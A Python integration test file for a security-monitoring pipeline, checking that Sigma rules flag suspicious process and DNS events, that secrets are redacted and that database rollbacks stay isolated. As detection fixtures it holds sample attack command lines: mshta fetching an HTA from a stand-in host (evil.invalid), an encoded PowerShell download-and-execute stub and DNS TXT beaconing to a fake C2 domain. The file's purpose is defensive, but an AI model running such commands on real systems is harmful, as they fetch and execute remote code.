"""
AutoSOC Day 36 Central Integration Tests — Cross-Team Week 6 Foundation Convergence

Verifies combined cross-developer execution cleanly:
  - Pranjal's `DeterministicFeatureExtractor` + `SigmaDetectionEngine` + 5 YAML rules
  - DJ's `DetectionResultPipelineService`, savepoint-safe `results_repository`,
    `IngestionService.ingest_envelope()`, `KafkaIngestionBridge.process_message()`,
    and PostgreSQL Migration 009 (`detection_results`)
  - Day 28 compatibility bridge (`sigma_result_to_detection_candidate` -> `upsert_detection`)
  - Real `AsyncSession` rollback fault isolation inside `IngestionService`
"""

import asyncio
from datetime import datetime, timezone
import json
from pathlib import Path
import sys
from typing import Any, Dict, List
from uuid import uuid4

import pytest
from sqlalchemy import delete, select
from sqlalchemy.exc import IntegrityError
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine
from sqlalchemy.pool import NullPool

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.core.config import settings  # noqa: E402
from app.db.session import _init_db_schema, close_db, engine as global_db_engine  # noqa: E402
from app.detection.models import (  # noqa: E402
    DetectionLifecycleHistoryRecord,
    DetectionRecord,
    DetectionResultRecord,
)
from app.detection.repository import upsert_detection  # noqa: E402
from app.detection.result_service import (  # noqa: E402
    DetectionResultPipelineService,
    normalized_event_to_pipeline_dict,
    to_detection_result_dto,
)
from app.detection.results_repository import (  # noqa: E402
    persist_detection_result,
    query_detection_results,
)
from app.detection.schemas import DetectorTypeEnum  # noqa: E402
from app.detection.sigma_engine import (  # noqa: E402
    SigmaDetectionEngine,
    sigma_result_to_detection_candidate,
)
from app.detection.sigma_pipeline import load_sigma_rules_from_directory  # noqa: E402
from app.events.features import DeterministicFeatureExtractor  # noqa: E402
from app.events.ingestion_service import IngestionService  # noqa: E402
from app.events.kafka_bridge import KafkaIngestionBridge  # noqa: E402
from app.events.kafka_contract import KafkaTopic  # noqa: E402
from app.events.models import EventEnrichment, NormalizedEvent, RawEventEnvelope  # noqa: E402
from app.events.normalization_service import NormalizationService  # noqa: E402
from app.events.protocols import (  # noqa: E402
    DetectionEngineProtocol,
    FeatureExtractorProtocol,
    NormalizedEventDetectionHookProtocol,
)
from app.events.schemas import EventFeatures  # noqa: E402
from app.events.validation import compute_raw_hash  # noqa: E402
from app.services.kafka_client import KafkaService  # noqa: E402
from app.services.redis_client import RedisService  # noqa: E402
from tests.test_day34_redis_kafka_runtime import (  # noqa: E402
    FakeKafkaConsumer,
    FakeKafkaMessage,
    RecordingKafkaProducer,
)
from tests.test_day36_detection_results_foundation import InMemoryDetectionResultsSession  # noqa: E402

_RULES_DIR = BACKEND_ROOT / "app" / "detection" / "rules_sigma"
_SENSOR_PREFIX = "day36-central-int-"
_CENTRAL_HOST = "wkst-day36-central.corp.local"


def _sysmon_proc_xml(image: str, cmd: str, parent: str = r"C:\Windows\explorer.exe") -> str:
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>1</EventID>"
        "<EventRecordID>9101</EventRecordID><TimeCreated SystemTime='2026-12-04T16:00:00.000Z'/>"
        f"<Computer>{_CENTRAL_HOST}</Computer></System>"
        "<EventData>"
        "<Data Name='User'>CORP\\alice</Data>"
        f"<Data Name='Image'>{image}</Data>"
        f"<Data Name='CommandLine'>{cmd}</Data>"
        f"<Data Name='ParentImage'>{parent}</Data>"
        "<Data Name='ProcessId'>5200</Data>"
        "<Data Name='ParentProcessId'>1100</Data>"
        f"<Data Name='Hashes'>SHA256={'e' * 64}</Data>"
        "</EventData></Event>"
    )


def _envelope_dict(source_type: str, raw_payload: str, tag: str) -> Dict[str, Any]:
    return {
        "ingestion_id": str(uuid4()),
        "source_type": source_type,
        "sensor_id": f"{_SENSOR_PREFIX}{tag}",
        "ingest_time": "2026-12-04T16:05:00.000Z",
        "raw_hash": compute_raw_hash(raw_payload),
        "raw_payload": raw_payload,
    }


def _make_pg_factory():
    pg_uri = settings.async_database_uri.replace("@localhost:", "@127.0.0.1:")
    eng = create_async_engine(pg_uri, poolclass=NullPool)
    fac = async_sessionmaker(eng, class_=AsyncSession, expire_on_commit=False, autoflush=False)
    return eng, fac


async def _cleanup_central_pg() -> None:
    eng, fac = _make_pg_factory()
    try:
        async with fac() as s:
            subq_norm = (
                NormalizedEvent.__table__.select()
                .with_only_columns(NormalizedEvent.event_id)
                .where(
                    NormalizedEvent.sensor_id.like(f"{_SENSOR_PREFIX}%"),
                    NormalizedEvent.event_id.is_not(None),
                )
            )
            await s.execute(
                delete(DetectionResultRecord).where(
                    DetectionResultRecord.source_event_id.in_(subq_norm)
                )
            )
            subq_det = (
                DetectionRecord.__table__.select()
                .with_only_columns(DetectionRecord.detection_id)
                .where(DetectionRecord.host == _CENTRAL_HOST)
            )
            await s.execute(
                delete(DetectionLifecycleHistoryRecord).where(
                    DetectionLifecycleHistoryRecord.detection_id.in_(subq_det)
                )
            )
            await s.execute(delete(DetectionRecord).where(DetectionRecord.host == _CENTRAL_HOST))
            subq_raw = (
                RawEventEnvelope.__table__.select()
                .with_only_columns(RawEventEnvelope.ingestion_id)
                .where(RawEventEnvelope.sensor_id.like(f"{_SENSOR_PREFIX}%"))
            )
            await s.execute(
                delete(EventEnrichment).where(EventEnrichment.ingestion_id.in_(subq_raw))
            )
            await s.execute(
                delete(NormalizedEvent).where(NormalizedEvent.sensor_id.like(f"{_SENSOR_PREFIX}%"))
            )
            await s.execute(
                delete(RawEventEnvelope).where(RawEventEnvelope.sensor_id.like(f"{_SENSOR_PREFIX}%"))
            )
            await s.commit()
    finally:
        await eng.dispose()


def test_day36_cross_team_pipeline_unit_and_rollback_isolation() -> None:
    """
    Verify DJ's DetectionResultPipelineService + IngestionService integrate cleanly
    with Pranjal's DeterministicFeatureExtractor + SigmaDetectionEngine across
    multi-rule evaluation, secret redaction, and hook DB rollback fault isolation.
    """
    report = load_sigma_rules_from_directory(_RULES_DIR)
    assert report.issues == ()
    assert len(report.rules) == 5

    extractor = DeterministicFeatureExtractor()
    sigma_engine = SigmaDetectionEngine(report.rules, feature_extractor=extractor)
    pipeline_svc = DetectionResultPipelineService(
        feature_extractor=extractor,
        detector=sigma_engine,
    )
    assert isinstance(extractor, FeatureExtractorProtocol)
    assert isinstance(sigma_engine, DetectionEngineProtocol)
    assert isinstance(pipeline_svc, NormalizedEventDetectionHookProtocol)

    async def _run() -> None:
        sess = InMemoryDetectionResultsSession()
        ing_svc = IngestionService(dedup_cache=RedisService())
        norm_svc = NormalizationService()

        # Dual match: Office WINWORD -> mshta with http:// matches both T1218 and T1055
        dual_env = _envelope_dict(
            "sysmon",
            _sysmon_proc_xml(
                image=r"C:\Windows\System32\mshta.exe",
                cmd="mshta.exe http://evil.invalid/payload.hta --api-key=SuperSecret36",
                parent=r"C:\Program Files\Microsoft Office\Office16\WINWORD.EXE",
            ),
            "unit-dual",
        )
        resp = await ing_svc.ingest_envelope(
            sess,
            dual_env,
            normalization_service=norm_svc,
            detection_hook=pipeline_svc,
        )
        assert resp.normalization_status == "normalized"
        assert resp.event_id is not None
        assert len(sess.detection_result_rows) == 2
        techs = sorted({t for r in sess.detection_result_rows for t in r.mitre_techniques})
        assert techs == ["T1055", "T1218"]
        serialized = json.dumps([to_detection_result_dto(r).model_dump() for r in sess.detection_result_rows])
        assert "SuperSecret36" not in serialized

        # Hook hitting IntegrityError + session.rollback() still lets IngestionService return cleanly
        class _RollbackFailingHook:
            async def process_normalized_event(
                self, session: AsyncSession, normalized_event: NormalizedEvent
            ) -> Dict[str, Any]:
                await session.rollback()
                raise IntegrityError("INSERT", {}, Exception("simulated constraint rollback"))

        failing_hook = _RollbackFailingHook()

        rb_env = _envelope_dict(
            "suricata",
            json.dumps(
                {
                    "timestamp": "2026-12-04T16:00:00.000Z",
                    "event_type": "alert",
                    "host": "sur-unit-rb",
                    "src_ip": "10.0.0.15",
                    "dest_ip": "93.184.216.34",
                    "alert": {"severity": 2, "signature": "Rollback Isolation Test"},
                }
            ),
            "unit-rb",
        )
        rb_resp = await ing_svc.ingest_envelope(
            sess,
            rb_env,
            normalization_service=norm_svc,
            detection_hook=failing_hook,  # type: ignore[arg-type]
        )
        assert rb_resp.ingestion_id == rb_env["ingestion_id"]
        assert rb_resp.normalization_status == "normalized"

    asyncio.run(_run())


def test_day36_live_cross_team_sigma_features_postgres_and_kafka_convergence() -> None:
    """
    Verify live PostgreSQL convergence across DJ + Pranjal components:
      - Multi-rule Sysmon match -> `detection_results` + Day 28 `detections` bridge
      - Savepoint duplicate replay leaves caller `NormalizedEvent` ORM un-expired
      - PowerShell EncodedCommand redaction & `possible_duplicate=True` exclusion
      - KafkaIngestionBridge -> Zeek DNS C2 (`T1071.004`) persistence & commit
      - Feature extraction parity across `suricata`, `auth`, and `windows_event_log`
      - Real PG constraint violation rollback inside detection hook isolated cleanly
    """
    async def _run() -> None:
        try:
            global_db_engine.sync_engine.dispose(close=False)
            try:
                await asyncio.wait_for(_init_db_schema(), timeout=15.0)
            finally:
                await close_db()
                await global_db_engine.dispose()
        except Exception as exc:
            pytest.skip(f"Live PostgreSQL unavailable for central integration tests: {exc}")
            return

        pg_eng, pg_fac = _make_pg_factory()
        await _cleanup_central_pg()
        try:
            report = load_sigma_rules_from_directory(_RULES_DIR)
            assert report.issues == () and len(report.rules) == 5

            extractor = DeterministicFeatureExtractor()
            sigma_engine = SigmaDetectionEngine(report.rules, feature_extractor=extractor)
            pipeline_svc = DetectionResultPipelineService(
                feature_extractor=extractor,
                detector=sigma_engine,
            )
            redis_svc = RedisService()
            ing_svc = IngestionService(dedup_cache=redis_svc)
            norm_svc = NormalizationService()

            # 1. Dual Sigma match via HTTP-style IngestionService + idempotent savepoint replay
            dual_env = _envelope_dict(
                "sysmon",
                _sysmon_proc_xml(
                    image=r"C:\Windows\System32\mshta.exe",
                    cmd="mshta.exe http://evil.invalid/a.hta",
                    parent=r"C:\Program Files\Microsoft Office\Office16\WINWORD.EXE",
                ),
                "pg-dual",
            )
            async with pg_fac() as s:
                r_dual = await ing_svc.ingest_envelope(
                    s,
                    dual_env,
                    normalization_service=norm_svc,
                    detection_hook=pipeline_svc,
                )
                assert r_dual.normalization_status == "normalized" and r_dual.event_id is not None

                rows, total = await query_detection_results(s, source_event_id=r_dual.event_id)
                assert total == 2
                assert sorted({t for row in rows for t in row.mitre_techniques}) == ["T1055", "T1218"]

                norm_row = await s.scalar(
                    select(NormalizedEvent).where(NormalizedEvent.event_id == r_dual.event_id)
                )
                assert norm_row is not None
                replay = await pipeline_svc.process_normalized_event(s, norm_row)
                assert replay["created"] == 0 and replay["deduplicated"] == 2

                # Savepoint idempotency must leave caller `norm_row` un-expired for downstream calls
                candidate = sigma_result_to_detection_candidate(
                    to_detection_result_dto(rows[0]),
                    norm_row,
                )
                det_rec, disp = await upsert_detection(s, candidate)
                assert disp == "created" and det_rec.rule_id == rows[0].detector_id

            # 2. PowerShell EncodedCommand redaction + duplicate suppression (`possible_duplicate=True`)
            ps_payload = _sysmon_proc_xml(
                image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                cmd="powershell.exe -NoP -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA= --password=CentralSecret77",
            )
            ps_env = _envelope_dict("sysmon", ps_payload, "pg-ps1")
            async with pg_fac() as s:
                r_ps = await ing_svc.ingest_envelope(
                    s,
                    ps_env,
                    normalization_service=norm_svc,
                    detection_hook=pipeline_svc,
                )
                assert r_ps.event_id is not None
                ps_rows, ps_total = await query_detection_results(s, source_event_id=r_ps.event_id)
                assert ps_total == 1 and ps_rows[0].mitre_techniques == ["T1059.001"]
                assert "CentralSecret77" not in json.dumps(
                    to_detection_result_dto(ps_rows[0]).model_dump()
                )

            dup_env = _envelope_dict("sysmon", ps_payload, "pg-ps-dup")
            async with pg_fac() as s:
                dup_raw = RawEventEnvelope(
                    ingestion_id=dup_env["ingestion_id"],
                    source_type="sysmon",
                    sensor_id=dup_env["sensor_id"],
                    ingest_time=dup_env["ingest_time"],
                    raw_hash=dup_env["raw_hash"],
                    raw_payload=ps_payload,
                    payload_size_bytes=len(ps_payload.encode("utf-8")),
                    possible_duplicate=True,
                    processing_status="accepted",
                )
                s.add(dup_raw)
                await s.commit()
                await s.refresh(dup_raw)
                norm_dup = await norm_svc.normalize_and_persist(s, dup_raw)
                assert norm_dup.event_metadata.get("possible_duplicate") is True
                dup_res = await pipeline_svc.process_normalized_event(s, norm_dup)
                assert dup_res["status"] == "no_matches" and dup_res["created"] == 0

            # 3. KafkaIngestionBridge -> Zeek DNS C2 (T1071.004)
            zeek_dns = "\n".join(
                [
                    "#separator \\x09",
                    "#set_separator\t,",
                    "#empty_field\t(empty)",
                    "#unset_field\t-",
                    "#path\tdns",
                    "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tquery\tqtype_name",
                    "1796394700.0\tZC36Bad\t10.0.1.20\t53000\t10.0.1.53\t53\tudp\ta9f3c7d1e8b2049f6c5a3d8e7b1c2a9f.t1.c2.example.invalid\tTXT",
                ]
            )
            zeek_env = _envelope_dict("zeek", zeek_dns, "pg-kafka-zeek")
            producer = RecordingKafkaProducer()
            consumer = FakeKafkaConsumer()
            bridge = KafkaIngestionBridge(
                kafka=KafkaService(producer_factory=lambda _c: producer),
                ingestion_service=IngestionService(dedup_cache=redis_svc),
                normalization_service=norm_svc,
                detection_hook=pipeline_svc,
                session_factory=lambda: pg_fac(),
            )
            k_out = await bridge.process_message(
                FakeKafkaMessage(
                    topic=KafkaTopic.RAW_ZEEK.value,
                    value=json.dumps(zeek_env).encode("utf-8"),
                ),
                consumer=consumer,
            )
            assert k_out.outcome == "persisted" and k_out.committed is True and k_out.event_id is not None
            async with pg_fac() as s:
                z_rows, z_total = await query_detection_results(s, source_event_id=k_out.event_id)
                assert z_total == 1 and z_rows[0].mitre_techniques == ["T1071.004"]
                assert z_rows[0].feature_snapshot["dns"]["domain_entropy"] >= 3.8

            # 4. Feature extraction parity + zero false positives on benign Suricata / Auth / Windows EventLog
            benign_samples = [
                (
                    "suricata",
                    json.dumps(
                        {
                            "timestamp": "2026-12-04T16:00:00.000Z",
                            "event_type": "alert",
                            "host": "sur-central-01",
                            "src_ip": "10.0.0.5",
                            "dest_ip": "93.184.216.34",
                            "alert": {"severity": 1, "signature": "Benign Central Check"},
                        }
                    ),
                ),
                (
                    "auth",
                    "2026-12-04T16:00:00Z ssh-central-01 sshd[222]: Accepted publickey for alice from 10.0.0.9 port 51234 ssh2",
                ),
                (
                    "windows_event_log",
                    "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
                    "<System><Provider Name='Microsoft-Windows-Security-Auditing'/><EventID>4624</EventID>"
                    "<EventRecordID>55</EventRecordID><TimeCreated SystemTime='2026-12-04T16:00:00Z'/>"
                    "<Computer>dc01.corp.local</Computer></System><EventData>"
                    "<Data Name='TargetUserName'>alice</Data><Data Name='LogonType'>3</Data>"
                    "<Data Name='IpAddress'>10.0.0.9</Data></EventData></Event>",
                ),
            ]
            for idx, (src, payload) in enumerate(benign_samples):
                env = _envelope_dict(src, payload, f"pg-benign-{idx}")
                async with pg_fac() as s:
                    resp_b = await ing_svc.ingest_envelope(
                        s,
                        env,
                        normalization_service=norm_svc,
                        detection_hook=pipeline_svc,
                    )
                    assert resp_b.normalization_status in ("normalized", "normalized_with_warnings")
                    norm_b = await s.scalar(
                        select(NormalizedEvent).where(NormalizedEvent.event_id == resp_b.event_id)
                    )
                    assert norm_b is not None
                    feats = EventFeatures(**extractor.extract_features(normalized_event_to_pipeline_dict(norm_b)))
                    assert feats.categorical.source == src
                    b_rows, b_total = await query_detection_results(s, source_event_id=resp_b.event_id)
                    assert b_total == 0

            # 5. Live PostgreSQL CHECK rollback inside detection hook never breaks HTTP IngestionService response
            class _ConstraintBreakingHook:
                async def process_normalized_event(
                    self, session: AsyncSession, normalized_event: NormalizedEvent
                ) -> Dict[str, Any]:
                    bad = DetectionResultRecord(
                        detection_id=str(uuid4()),
                        normalized_event_row_id=normalized_event.id,
                        source_event_id=normalized_event.event_id,
                        ingestion_id=normalized_event.ingestion_id,
                        source_event_ref={
                            "event_id": normalized_event.event_id,
                            "timestamp": normalized_event.event_timestamp,
                            "host": normalized_event.host,
                            "event_type": normalized_event.event_type,
                        },
                        detector_type=DetectorTypeEnum.RULE_SIGMA.value,
                        detector_id="sigma-constraint-test",
                        detector_version="1.0.0",
                        severity=99,  # triggers PostgreSQL ck_detection_results_severity_range -> rollback
                        confidence=1.0,
                    )
                    await persist_detection_result(session, bad)
                    return {}

            fail_env = _envelope_dict(
                "suricata",
                json.dumps(
                    {
                        "timestamp": "2026-12-04T16:00:00.000Z",
                        "event_type": "alert",
                        "host": "sur-central-fail",
                        "src_ip": "10.0.0.12",
                        "dest_ip": "93.184.216.34",
                        "alert": {"severity": 2, "signature": "Constraint Isolation"},
                    }
                ),
                "pg-constraint-rb",
            )
            async with pg_fac() as s:
                res_iso = await ing_svc.ingest_envelope(
                    s,
                    fail_env,
                    normalization_service=norm_svc,
                    detection_hook=_ConstraintBreakingHook(),  # type: ignore[arg-type]
                )
                assert res_iso.ingestion_id == fail_env["ingestion_id"]
                assert res_iso.normalization_status == "normalized"
                assert res_iso.event_id is not None
        finally:
            await pg_eng.dispose()
            await _cleanup_central_pg()

    asyncio.run(_run())
